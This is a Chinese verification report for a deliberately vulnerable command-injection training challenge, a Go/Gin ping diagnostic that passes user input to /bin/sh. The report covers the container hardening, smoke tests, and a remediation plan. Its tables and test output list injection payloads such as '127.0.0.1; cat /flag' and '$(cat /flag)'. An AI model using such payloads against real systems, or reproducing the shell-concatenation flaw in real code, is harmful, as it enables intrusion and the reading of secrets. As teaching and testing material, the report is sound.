# cmdi-go-gin 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/cmdi-go-gin`（命令注入，Go · Gin · Debian ping；故意漏洞版）
> 结论：**全部通过**。最终镜像在非 root、`cap_drop: ALL`、`no-new-privileges` 与 128MiB 内存限制下稳定运行；正常 `ping` 诊断真实可用；`127.0.0.1; cat /flag` 从诊断输出读取 flag，`/verify` 通关正常；自定义 FLAG 双实例隔离与容器重启均通过。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11；Docker Desktop，Linux 容器（WSL2，内核 `6.18.58.1-microsoft-standard-WSL2`） |
| Docker | 29.10.2 |
| Docker Compose | v5.8.1 |
| 构建镜像 | `golang:1.27.5-bookworm`（Go **1.27.5**） |
| 运行镜像 | `debian:bookworm-slim`；Gin **v1.13.0**；iputils-ping **3:20221126-1+deb12u1**；libcap2-bin **1:2.66-4+deb12u3+b1** |
| 应用二进制 | `CGO_ENABLED=0`，Linux amd64 静态构建；`-trimpath -ldflags="-s -w"` |
| 测试 | Python **3.14.7**（冒烟测试仅标准库）；Node.js **v24.21.0**（仅 `node --check` 校验前端脚本） |
| Compose 项目 | `cns-cmdi`（主实例）；`cns-cmdi-custom`（隔离验证实例，测试后已删除） |
| 最终镜像 | `cns-range/cmdi-go-gin:latest`，镜像 ID `ddf19c4bff15`，约 **135MB** |
| 主容器 | `cns-cmdi-app-1`；宿主端口 **18005** → 容器 **8080**；`healthy` |
| 自定义实例 | `cns-cmdi-custom-app-1`；宿主端口 18015；使用自定义 `FLAG`，验证后已 `down` |

本次验证只操作了 `cns-cmdi` 与 `cns-cmdi-custom` 两个自建项目；未停止、删除或重建其他已有容器。

## 2. 镜像构建

构建命令（项目目录 `challenges/cmdi-go-gin/`）：

```powershell
$env:HOST_PORT = '18005'
docker compose -p cns-cmdi build --progress plain
```

- 最终构建退出码 **0**；完整输出见 [`build-output.txt`](build-output.txt)。
- 最终镜像：`cns-range/cmdi-go-gin:latest`，镜像 ID `ddf19c4bff15`（完整 `sha256:ddf19c4bff15f4f51c23f9ea58cff3d562945e63197965675f55a86bd5eeab64`），大小 **135MB**。
- 构建上下文不包含 `docs/`、`scripts/`、`README.md`、`meta.json` 等；`go.mod` / `go.sum` 锁定 Gin v1.13.0 及依赖，多阶段构建后运行镜像不含 Go 工具链。

构建与运行中遇到并已解决的问题：

1. **Go 模块代理网络**：宿主机第一次 `go mod tidy` 连接 `proxy.golang.org` 时 IPv6 地址超时。改用 `GOPROXY=https://goproxy.cn,direct` 后成功生成 `go.sum`。`Dockerfile` 中设置 `GOPROXY=https://goproxy.cn|https://proxy.golang.org|direct`（管道分隔，任一代理失败可回退），最终 Docker 构建成功。
2. **非 root ping 的 EPERM**：初版配置同时使用 `cap_drop: ALL`、`no-new-privileges:true` 与 `ping_group_range` sysctl，但 Debian 的 `/usr/bin/ping` 带文件 capability `cap_net_raw=ep`。实测正常诊断返回 200 但 `exitCode=126`、输出 `/bin/sh: 1: ping: Operation not permitted`；直接 `docker exec ... ping` 报 `exec /usr/bin/ping: operation not permitted`。对照实验结果为：
   - 默认 capability + `no-new-privileges` + sysctl：ping 成功；
   - `cap_drop: ALL` + `no-new-privileges` + sysctl + 原版带文件 capability 的 ping：execve 失败；
   - `cap_drop: ALL` + `no-new-privileges` + sysctl + 不含文件 capability 的 ping 副本：ping 成功。
   最终方案是在 `Dockerfile` 中安装 `libcap2-bin`，执行 `setcap -r /usr/bin/ping` 并断言 `getcap /usr/bin/ping` 为空；`compose` 保留 `cap_drop: ALL` 与 `no-new-privileges`，只通过容器级 `net.ipv4.ping_group_range: "0 2147483647"` 使用非特权 ICMP datagram socket。未改成 root，也未添加 `NET_RAW`。
3. **冒烟测试误报一次**：`app.js` 的注释中曾出现 `innerHTML` 字样，静态检查命中。移除注释中的该措辞后重建，测试 22/22 通过；前端实际渲染仍只使用 `textContent`。

## 3. 启动、运行时与资源验证

最终启动/重建命令：

```powershell
$env:HOST_PORT = '18005'
docker compose -p cns-cmdi up -d --force-recreate --no-build
```

启动日志（最终镜像）：

```text
[entrypoint] instance flag loaded into /flag (value hidden).
[entrypoint] starting NetOps connectivity diagnostics on 0.0.0.0:8080 ...
2026/12/29 21:11:14 NetOps connectivity diagnostics listening on :8080 (release mode)
```

2026-12-29 21:12 重启后再次出现同样的入口与监听日志（时间戳为 21:12:13），没有打印 flag 值。`docker compose -p cns-cmdi ps` 显示 `Up ... (healthy)`，端口 `0.0.0.0:18005->8080/tcp`。

安全与资源实测（完整记录见 [`runtime-inspection.txt`](runtime-inspection.txt)）：

| 项目 | 实测结果 |
|---|---|
| `docker inspect` 用户 | `User=10001:10001` |
| 内存 / CPU / PID 限制 | `Memory=134217728`（128MiB）、`NanoCpus=1000000000`（1 CPU）、`PidsLimit=128` |
| capability | `CapDrop=["ALL"]`；`SecurityOpt=["no-new-privileges:true"]` |
| sysctl | `Sysctls={"net.ipv4.ping_group_range":"0 2147483647"}` |
| 进程 1 | `Name: netops`；`Uid/Gid` 10001；`CapInh`/`CapPrm`/`CapEff`/`CapBnd`/`CapAmb` 均为 `0000000000000000` |
| `ping` 文件 capability | `getcap /usr/bin/ping` 无输出（已移除） |
| 容器内 `/proc/sys/net/ipv4/ping_group_range` | `0\t2147483647` |
| `/flag` 元数据（不打印值） | `netops netops 600 /flag 27 bytes` |
| `/app/flag.txt` 元数据（开发回退） | `root root 644 /app/flag.txt 27 bytes` |
| 内存峰值 | 最终重启回归后 cgroup `memory.peak=11505664` 字节 ≈ **10.97MiB / 128MiB** |
| `memory.events` | `low 0 / high 0 / max 0 / oom 0 / oom_kill 0 / oom_group_kill 0` |
| 空闲 `docker stats` | `mem=4.59MiB / 128MiB`，`memPerc=3.59%`，`pids=8`，`cpu=0.00%` |
| 日志 flag 泄露检查 | 应用日志中 `flag{` 字面量匹配结果为 `False` |
| 是否 root | 否。入口脚本、应用进程与诊断子进程均以 uid 10001 运行（`127.0.0.1; id` 诊断输出亦确认） |

补充说明：

- `docker compose -p cns-cmdi config` 返回有效配置；解析后的端口为 `published: "18005"`、`target: 8080`。
- 容器没有设置 `container_name`，由 Compose 生成 `cns-cmdi-app-1`；项目名隔离有效。
- 运行镜像不包含 curl/wget；Compose healthcheck 直接使用 `/app/netops healthcheck` 子命令，行为是请求本机 `GET /healthz` 并要求 HTTP 200 且 `status=UP`。
- `GIN_MODE=release` 同时由 Compose 环境变量和 `gin.SetMode(gin.ReleaseMode)` 设置；启动日志确认 release 模式，没有 Gin debug 路由输出。

## 4. 功能与攻击链验证

最终镜像在 `http://127.0.0.1:18005` 上的关键请求与响应：

| 请求 | 实际结果 |
|---|---|
| `GET /healthz` | `200 {"service":"netops-diagnostics","status":"UP"}` |
| `GET /` | `200`，4106 字节；含「连通性诊断」「NetOps 网络巡检」与诊断表单；不含题面、Hint、`/verify`、`flag{` 或 Flag 表单 |
| `GET /static/style.css` | `200`，`Content-Type: text/css; charset=utf-8` |
| `GET /static/app.js` | `200`；含 `textContent`，不含 `innerHTML`、`insertAdjacentHTML`、`outerHTML`、`document.write`、`eval(` |
| `POST /api/diagnose {"host":"127.0.0.1"}` | `200`，`exitCode=0`，`durationMs=1030`（本次最终冒烟），输出含 `ttl=` 与 `0% packet loss` 的真实 ICMP 回显；`timedOut=false`、`truncated=false` |
| `POST /api/diagnose {"host":"localhost"}` | `200`，`exitCode=0`，输出含真实 ICMP 回显 |
| `POST /api/diagnose {"host":"   "}` | `400 {"error":"请输入目标主机或 IP 地址。"}` |
| `POST /api/diagnose {"host":"aaaa...(513 字符)"}` | `400 {"error":"目标地址过长，最多支持 512 个字符。"}` |
| `POST /api/diagnose` + 畸形 JSON | `400 {"error":"请求格式不正确，请输入 JSON 请求体。"}` |
| `POST /verify {"flag":"flag{definitely_wrong}"}` | `200 {"passed":false}` |
| `POST /verify {"not_flag":"x"}`（缺失） | `200 {"passed":false}` |
| `POST /verify {"flag":""}`（空值） | `200 {"passed":false}` |
| `POST /verify {"flag":12345}`（非字符串） | `200 {"passed":false}` |
| `POST /api/diagnose {"host":"127.0.0.1; cat /flag"}` | `200`，`exitCode=0`；`output` 在 ping 统计后包含 `flag{dev_cmdi_go_gin_2026}` |
| `POST /verify {"flag":"flag{dev_cmdi_go_gin_2026}"}`（注入所得） | `200 {"passed":true}` |
| `POST /api/diagnose {"host":"127.0.0.1; id"}` | `200`，`exitCode=0`；输出含 `uid=10001(netops) gid=10001(netops) groups=10001(netops)` |
| `POST /api/diagnose {"host":"127.0.0.1; exit 7"}` | `200`，`exitCode=7` |
| `GET /flag`、`GET /flag.txt`、`GET /app/flag.txt` | 均为 `404`，响应中不含 flag |

正常诊断的典型响应（实际运行节选，`durationMs` 因运行波动略有不同）：

```json
{
  "host": "127.0.0.1",
  "output": "PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.048 ms\n64 bytes from 127.0.0.1: icmp_seq=2 ttl=64 time=0.039 ms\n\n--- 127.0.0.1 ping statistics ---\n2 packets transmitted, 2 received, 0% packet loss, time 1024ms\n...",
  "exitCode": 0,
  "durationMs": 1025,
  "timedOut": false,
  "truncated": false
}
```

命令注入的典型响应（实际运行节选）：

```json
{
  "host": "127.0.0.1; cat /flag",
  "output": "PING 127.0.0.1 ...\n2 packets transmitted, 2 received, 0% packet loss, time 1007ms\n...\nflag{dev_cmdi_go_gin_2026}\n",
  "exitCode": 0,
  "durationMs": 1009,
  "timedOut": false,
  "truncated": false
}
```

### 4.1 冒烟测试

命令：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18005 --expected-flag "flag{dev_cmdi_go_gin_2026}"
```

最终镜像（含重启回归）结果：**22/22 通过，退出码 0**，完整输出见 [`smoke-test-output.txt`](smoke-test-output.txt)。摘录：

```text
[PASS] healthz returns 200 UP | HTTP 200 {"service":"netops-diagnostics","status":"UP"}
[PASS] home page renders the light NetOps connectivity diagnostics UI | HTTP 200 bytes=4106
[PASS] normal diagnosis of 127.0.0.1 sends real ICMP echo and exits 0 | HTTP 200 exitCode=0 durationMs=1030
[PASS] command injection `127.0.0.1; cat /flag` returns exit 0 with the flag in stdout | HTTP 200 exitCode=0 output_tail=flag{dev_cmdi_go_gin_2026}
[PASS] /verify accepts the flag extracted via command injection | HTTP 200 {"passed":true} | extracted=flag{dev_cmdi_go_gin_2026}
[PASS] injected `id` confirms the diagnostic shell runs as non-root uid 10001 | HTTP 200 exitCode=0 output_tail=uid=10001(netops) gid=10001(netops) groups=10001(netops)
[PASS] injected `exit 7` is reported as exitCode 7 in the diagnosis result | HTTP 200 exitCode=7
[PASS] flag files are not publicly served over HTTP | /flag=404, /flag.txt=404, /app/flag.txt=404
=== RESULT: 22/22 checks passed, 0 failed ===
```

### 4.2 界面与前端

- 首页为浅色简洁的 NetOps 连通性诊断工具；未渲染题面、Hint、分值、Flag 提交表单、`/verify` 入口或“这是漏洞”的文字。
- `app.js` 通过 `fetch('/api/diagnose')` 调用接口，使用 `textContent` 写入输出、目标、退出码、耗时；没有 HTML 拼接。
- `node --check src/web/static/app.js` 退出码 0（Node v24.21.0）。
- 本阶段未用真实浏览器执行点击自动化；首页已由 Edge 无头浏览器实际渲染并保存为 [`01-netops-diagnostics.png`](01-netops-diagnostics.png)。接口行为、静态 JS 流量与静态检查均已按上文验证。

## 5. 自定义 FLAG 与重启验证

### 5.1 自定义 FLAG 实例 B

实例 A（`cns-cmdi`，18005，开发默认 flag）运行期间，用**最终镜像**启动实例 B：

```powershell
$env:FLAG = 'flag{custom-cmdi-instance-b-7c4e2a91}'
$env:HOST_PORT = '18015'
docker compose -p cns-cmdi-custom up -d --no-build
```

结果：

| 检查 | 实际结果 |
|---|---|
| 两实例并存 | 主容器 `cns-cmdi-app-1`（18005，healthy）与 `cns-cmdi-custom-app-1`（18015，healthy）同时运行 |
| 实例 B 启动 | 约 5 秒后 `healthy` |
| 实例 B 冒烟测试 | **22/22 通过**；`127.0.0.1; cat /flag` 输出 `flag{custom-cmdi-instance-b-7c4e2a91}`，不是开发默认值；完整输出见 [`custom-flag-smoke-test-output.txt`](custom-flag-smoke-test-output.txt) |
| B 的 `/verify` + 开发默认 flag | `{"passed":false}` |
| B 的 `/verify` + B 自定义 flag | `{"passed":true}` |
| A 的 `/verify` + B 自定义 flag | `{"passed":false}` |
| A 的 `/verify` + 开发默认 flag | `{"passed":true}` |
| 清理 | `docker compose -p cns-cmdi-custom down` 成功，实例 A 仍为 healthy |

交叉校验原文见 [`custom-flag-cross-verify.txt`](custom-flag-cross-verify.txt)：`B+dev={"passed":false} A+Bcustom={"passed":false} B+Bcustom={"passed":true}`。

### 5.2 重启

对最终镜像的主实例执行 `docker compose -p cns-cmdi restart`，约 **5 秒**后恢复 `healthy`；再次运行完整冒烟测试 **22/22 通过**。入口脚本重新读取当前 `FLAG` 并覆盖 `/flag`，当前值没有被写死或丢失。最终镜像 ID 在整个验证期间保持 `ddf19c4bff15`。

## 6. 修复验证思路（未应用到本漏洞版）

本交付保留故意漏洞，不修改运行行为。修复时建议：

1. 在 `runDiagnosis()` 中去掉 `/bin/sh -c`，改为 `exec.CommandContext(ctx, "ping", "-c", "2", "-W", "1", host)`，让 host 始终只是单一 argv，不能被 shell 解释。
2. 在入口处用 `net.ParseIP` 与严格主机名标签正则校验 host，拒绝空值、超长、空白、shell 元字符和以 `-` 开头的值；非法输入返回 400。
3. 保留现有非 root、`cap_drop: ALL`、`no-new-privileges`、ping_group_range sysctl、超时、进程组终止与输出上限；在生产环境进一步将 flag 明文移出业务容器或仅保存哈希。
4. 回归时验证：`127.0.0.1` / `localhost` 仍成功；`127.0.0.1; cat /flag`、`127.0.0.1 && cat /flag`、`$(cat /flag)` 等 payload 被 400 拒绝（或作为单一非法主机参数失败），输出不出现 flag；`-c 1 127.0.0.1` 不被当作 ping 选项；`/verify` 正反例与 `/flag` 404 保持不变。
5. 更新冒烟测试为“攻击被拦截”的断言；当前 `scripts/smoke_test.py` 断言的是漏洞版行为，修复后不能直接沿用。

代码级修复示例与安全校验函数详见 [`README.md`](../../README.md) 第八节。

## 7. 已知局限

1. **故意漏洞**：诊断接口可在容器内执行任意 shell 命令，属于教学靶场的核心设计；不得部署到公网。资源限制与最小权限只限制影响面，不消除漏洞。
2. **无认证/无限流/无 CSRF 保护**：`/api/diagnose` 与 `/verify` 都公开；由平台/调度器负责访问控制与每实例隔离，本应用没有登录或速率限制。
3. **ping 依赖容器 sysctl**：必须保留 `net.ipv4.ping_group_range` 与无文件 capability 的 ping。若调度器替换 Compose 配置或强制额外 capabilities，可能使正常 ping 失败；请按第 3 节实测配置保留。
4. **不支持只读根文件系统**：入口脚本需要以 uid 10001 写入预置 `/flag`；当前未启用 `read_only`，也没有额外挂载卷。
5. **Flag 回退**：镜像内 `/app/flag.txt` 保留开发默认值；生产必须注入唯一 `FLAG`，否则会使用开发默认值。`/verify` 期望值来自当前环境变量 `FLAG`。
6. **构建需要网络**：基础镜像、Debian 包（iputils-ping、libcap2-bin）和 Go 模块需从外部获取；本交付未提供完全离线构建包。`go.sum` 与 `go.mod` 锁定依赖。
7. **资源保护的上限**：8 秒超时、64 KiB 输出、512 字符 host、128MiB 内存、128 PID 与 1 CPU，降低但不能完全排除资源滥用；cmd 注入仍可能启动多个子进程直到超时。`pids_limit` 与容器隔离是必要的。
8. **页面截图**：首页由 Edge 无头浏览器实际渲染，见 `01-netops-diagnostics.png`；点击交互未做浏览器自动化。

## 8. 交付自检

- [x] `docker-compose.yml`、`Dockerfile`、`.dockerignore`、`meta.json`、`flag.txt`、`README.md`、完整 `src/`、`scripts/smoke_test.py`、`docs/evidence/smoke-test-output.txt`、`docs/evidence/verification-report.md` 齐全。
- [x] `meta.json` 保留 `id=cmdi-go-gin`、`owasp=A05:2025`、`category=命令注入`、`appPort=8080`、`memoryLimit=128m`、`flagType=env`、`verifyPath=/verify`、`timeoutMinutes=30`。
- [x] `docker compose -p cns-cmdi config` 可用，`HOST_PORT=18005` 启动成功，主容器 `healthy`。
- [x] 单容器、服务名 `app`、非 root uid 10001、`mem_limit 128m`、`cpus 1.0`、`pids_limit 128`、`cap_drop: ALL`、`no-new-privileges`、`restart: "no"`、健康检查齐全。
- [x] 正常 `127.0.0.1` / `localhost` 诊断真实可用；真实命令注入可从诊断输出读取当前 `/flag`；`/verify` 正反例正确。
- [x] 最终镜像冒烟测试 **22/22**（含重启回归）；自定义 FLAG 隔离实例 **22/22** 且交叉校验通过。
- [x] 启动日志、首页、`/healthz`、静态资源路径不泄露 flag；`/flag`、`/flag.txt`、`/app/flag.txt` HTTP 访问为 404。
- [x] 只修改目标目录内文件；未触碰其他场景、`fd/`、`FDtest/` 或 Git；未停止其他已有容器。
- [x] 页面截图（`01-netops-diagnostics.png`，Edge 无头浏览器实际渲染）。
